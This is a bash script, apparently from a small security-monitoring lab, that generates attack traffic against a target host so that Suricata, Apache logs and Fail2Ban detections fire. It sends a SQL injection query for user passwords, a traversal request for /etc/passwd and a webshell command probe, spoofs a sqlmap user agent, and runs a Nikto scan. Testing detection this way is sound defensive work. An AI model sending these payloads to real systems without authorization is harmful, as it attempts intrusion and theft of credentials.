#!/bin/bash
# Quét lỗ hổng web: Nikto + vài payload SQLi / path traversal / webshell
# -> Suricata (MINI-SOC WEB ...), Apache access log, Fail2Ban apache-*
source "$(dirname "$0")/common.sh"
banner "Payload thủ công (SQLi, traversal, webshell probe) -> http://$TARGET"
curl -s -o /dev/null -w "%{http_code} sqli\n"      "http://$TARGET/index.php?id=1%20UNION%20SELECT%20user,password%20FROM%20users"
curl -s -o /dev/null -w "%{http_code} traversal\n" "http://$TARGET/../../../../etc/passwd" --path-as-is
curl -s -o /dev/null -w "%{http_code} webshell\n"  "http://$TARGET/uploads/shell.php?cmd=id"
curl -s -o /dev/null -w "%{http_code} sqlmap-ua\n" -A "sqlmap/1.8#stable (https://sqlmap.org)" "http://$TARGET/?q=1"
banner "Nikto (giới hạn 60 giây)"
timeout 60 nikto -h "http://$TARGET" -Tuning 1234 -maxtime 55s -nointeractive || true
